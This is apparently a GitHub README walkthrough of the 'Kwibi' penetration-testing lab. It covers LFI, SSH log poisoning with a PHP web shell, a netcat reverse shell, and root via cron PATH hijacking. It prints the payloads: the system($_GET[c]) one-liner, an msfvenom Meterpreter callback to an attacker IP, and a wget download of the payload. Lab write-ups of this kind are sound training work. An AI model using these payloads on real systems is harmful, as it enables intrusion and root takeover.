# Kwibi – Cybersecurity Lab

## 📌 Overview

Kwibi is a Linux penetration testing lab focused on network enumeration, Local File Inclusion (LFI), log poisoning, PHP command execution, reverse shell access, Linux privilege escalation, and cron job misconfiguration.

The assessment begins with identifying exposed FTP, HTTP, and SSH services. Web enumeration reveals a vulnerable `secrets.php` page that accepts a filename through a URL parameter. This leads to an LFI vulnerability, which is further exploited through SSH authentication log poisoning to execute PHP commands and obtain a reverse shell as `www-data`.

During privilege escalation, a root cron job is found executing a command named `evolve` without an absolute path. Since the cron environment searches `/opt` before standard system directories, placing a malicious executable in `/opt` allows code execution as root.

## 🎯 Objectives

- Perform network and service enumeration.
- Identify hidden web application paths.
- Discover and exploit an LFI vulnerability.
- Understand SSH authentication log poisoning.
- Obtain a reverse shell using PHP command execution.
- Enumerate Linux permissions and SUID binaries.
- Identify insecure root cron job configurations.
- Exploit PATH hijacking for privilege escalation.
- Retrieve the final flag.

## 🖥️ Lab Information

| Category | Details |
|---|---|
| Machine Name | Kwibi |
| Target IP | `10.0.0.240` |
| Hostname | Kwibi |
| Operating System | Linux – Ubuntu |
| Domain | N/A |
| FTP | vsftpd 3.0.2 |
| Web Server | Apache 2.4.7 (Ubuntu) |
| SSH | OpenSSH 6.6.1p1 |
| SSH Port | 2022 |
| Initial Access | `www-data` |
| Final Access | `root` |

## 🛠️ Tools Used

- Kali Linux
- Nmap
- DIRB
- Hydra
- Netcat
- SSH
- msfvenom
- Metasploit Framework
- Python HTTP Server
- Linux command-line utilities

## 🔍 Methodology

### 1. Port Scanning and Service Enumeration

An initial Nmap scan is performed against the target:

```bash
nmap 10.0.0.240
```

A version detection scan is then performed:

```bash
nmap -sV -p 21,80,2022 10.0.0.240
```

**Discovered services:**

| Port | Service | Version |
|---|---|---|
| 21 | FTP | vsftpd 3.0.2 |
| 80 | HTTP | Apache 2.4.7 (Ubuntu) |
| 2022 | SSH | OpenSSH 6.6.1p1 |

The scan also identifies a `robots.txt` file containing several restricted paths.

### 2. Web Enumeration

The web server is accessed through a browser:

```text
http://10.0.0.240/
```

The website displays the Apache2 Debian default page.

The `robots.txt` file is examined to identify interesting paths. It contains entries such as:

- `/secrets/`
- `/includes/`
- `/scripts/`
- `/adminlogin.html`
- `/info.php`
- `/users/passwords.txt`

DIRB is used to discover additional web directories and files:

```bash
dirb http://10.0.0.240/ /usr/share/dirb/wordlists/big.txt -X .php,.txt,.html,.bak,.zip,.conf
```

**Important discoveries:**

- `adminlogin.html`
- `index.html`
- `info.php`
- `index.php`
- `robots.txt`
- `secrets.php`

### 3. Identifying the LFI Vulnerability

The discovered `secrets.php` page displays a message:

**"Want to gain access?"**

Clicking the link reveals that the page accepts a filename through a URL parameter:

```text
http://10.0.0.240/secrets.php?file=readme.txt
```

This behavior suggests that the application reads files based on user-controlled input.

The `/etc/passwd` file is requested through the parameter:

```text
http://10.0.0.240/secrets.php?file=/etc/passwd
```

The server returns the contents of the file, confirming a Local File Inclusion (LFI) vulnerability.

The output also reveals a non-default user account named `ellen`.

### 4. SSH Authentication Log Enumeration

The same LFI vulnerability is used to access the SSH authentication log:

```text
http://10.0.0.240/secrets.php?file=/var/log/auth.log
```

The authentication log contains usernames submitted during SSH login attempts.

This creates an opportunity for log poisoning: if attacker-controlled PHP code is written into the log and subsequently included by the vulnerable PHP page, the server may execute that code.

### 5. Preparing the PHP Payload

A PHP payload is prepared to execute commands passed through a URL parameter.

The report uses:

```php
<?php system($_GET[c]); ?>
```

The objective is to place this PHP code inside the SSH authentication log through an SSH login attempt.

### 6. Log Poisoning Using Hydra

Hydra is used to send the PHP payload as the SSH login name to the target's SSH service on port 2022.

The payload is submitted through authentication attempts, causing it to be recorded in the SSH authentication log.

The vulnerable `secrets.php` page is then used to include the log file.

When the PHP code inside the log is interpreted, commands supplied through the `c` parameter can execute on the target.

### 7. Obtaining the Reverse Shell

A Netcat listener is started on the attacking machine:

```bash
nc -lvnp 1234
```

The PHP command execution vulnerability is used to execute a reverse shell command that connects back to the attacking machine.

A connection is received from Kwibi, providing a shell as:

```text
www-data
```

The shell is upgraded to an interactive terminal using Python:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```

### 8. Linux Enumeration

After obtaining access as `www-data`, the system is enumerated.

The current user is checked:

```bash
whoami
```

SUID binaries are enumerated:

```bash
find / -perm -u=s 2>/dev/null
```

The captured enumeration does not identify a directly useful SUID binary for privilege escalation.

### 9. Cron Job Enumeration

The system-wide cron configuration is examined:

```bash
cat /etc/crontab
```

A suspicious entry is identified:

```text
* * * * * root evolve
```

The cron job runs the command `evolve` as root every minute.

The PATH configuration is also important:

```text
PATH=/opt:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

Because `/opt` appears before the standard system directories, a file named `evolve` placed in `/opt` can be executed by the root cron job.

This is a PATH hijacking vulnerability.

### 10. Creating the Malicious Executable

A Linux Meterpreter reverse TCP payload is generated using msfvenom:

```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.0.0.71 LPORT=4444 -f elf -o evolve
```

A simple Python HTTP server is started to transfer the payload:

```bash
python3 -m http.server 80
```

From the `www-data` shell, the payload is downloaded:

```bash
cd /opt
wget http://10.0.0.71/evolve
```

The PATH is updated so that `/opt` is searched first:

```bash
export PATH=/opt:$PATH
```

The executable permission is granted:

```bash
chmod 777 evolve
```

The malicious executable is now positioned where the root cron job will find it.

### 11. Root Access Through Cron PATH Hijacking

A Metasploit multi/handler is configured to receive the reverse connection.

The handler uses the corresponding payload and callback settings:

```text
Payload: linux/x64/meterpreter/reverse_tcp
LHOST: 10.0.0.71
LPORT: 4444
```

When the root cron job executes `evolve`, it finds and runs the malicious executable in `/opt`.

The reverse connection is received by Metasploit.

The following command is used to verify the session identity:

```text
getuid
```

The session reports:

```text
Server username: root
```

This confirms successful privilege escalation.

### 12. Post-Exploitation and Flag Retrieval

After obtaining the root session, the root directory is accessed:

```bash
pwd
```

The directory contents are listed:

```bash
ls
```

The final flag is read:

```bash
cat flag.txt
```

**Final Flag:**

```text
d7fccba57f4456a4724fb1dd7f17342a
```

## 🔐 Key Findings

| Finding | Description |
|---|---|
| Information Disclosure | `robots.txt` revealed potentially sensitive web paths. |
| Local File Inclusion | The `secrets.php` page accepted a user-controlled filename and exposed local files. |
| SSH Log Poisoning | Authentication log entries were used to introduce PHP code into an included log file. |
| Remote Command Execution | The LFI and log poisoning combination allowed PHP command execution. |
| Weak SSH Authentication | Hydra was used to submit repeated authentication attempts and poison the log. |
| Insecure Cron Configuration | A root cron job executed `evolve` without an absolute path. |
| PATH Hijacking | A malicious executable in `/opt` was executed by the root cron job. |
| Root Access | A reverse Meterpreter session was obtained with root privileges. |

## 🧠 Skills Learned

- Nmap network scanning.
- Service and version enumeration.
- Web directory discovery using DIRB.
- Understanding robots.txt.
- Local File Inclusion (LFI).
- SSH authentication log analysis.
- Log poisoning.
- PHP command execution.
- Reverse shell handling.
- Netcat listener configuration.
- Hydra usage.
- Linux SUID enumeration.
- Cron job enumeration.
- PATH hijacking.
- msfvenom payload generation.
- Metasploit reverse handler configuration.
- Linux privilege escalation.

## 📸 Screenshots

Suggested screenshot names for GitHub:

```text
Kwibi/
├── README.md
├── kwibi.pdf
└── Screenshots/
    ├── 01-nmap-port-scan.png
    ├── 02-apache-default-page.png
    ├── 03-robots-txt-enumeration.png
    ├── 04-dirb-directory-enumeration.png
    ├── 05-secrets-php-page.png
    ├── 06-lfi-etc-passwd.png
    ├── 07-ssh-auth-log-enumeration.png
    ├── 08-php-payload-preparation.png
    ├── 09-hydra-log-poisoning.png
    ├── 10-reverse-shell-listener.png
    ├── 11-www-data-shell.png
    ├── 12-suid-enumeration.png
    ├── 13-crontab-enumeration.png
    ├── 14-msfvenom-payload-generation.png
    ├── 15-payload-download-and-path.png
    ├── 16-metasploit-handler.png
    └── 17-root-flag.png
```

## ⚠️ Security Recommendations

- Restrict user-controlled file inclusion and use strict allowlists for permitted files.
- Never include authentication logs or other user-controlled files as PHP source code.
- Prevent attacker-controlled input from being interpreted as executable code.
- Apply SSH authentication rate limiting and strong password policies.
- Use absolute executable paths in cron jobs.
- Ensure cron-related directories are not writable by unprivileged users.
- Restrict write permissions on sensitive system directories such as `/opt`.
- Monitor scheduled jobs and investigate unexpected executable files.

## 📁 Repository Structure

```text
Kwibi/
├── README.md
├── kwibi.pdf
└── Screenshots/
    ├── 01-nmap-port-scan.png
    ├── 02-apache-default-page.png
    ├── 03-robots-txt-enumeration.png
    └── ...
```

## 👨‍💻 Author

**Kiran Ginjupalli**

Aspiring Cybersecurity Professional | VAPT | Linux Security

GitHub: [gkiran0](https://github.com/gkiran0)

## ⚖️ Disclaimer

This documentation is prepared for educational purposes and authorized cybersecurity lab practice only. The techniques demonstrated should only be used in systems and environments where explicit permission has been granted.
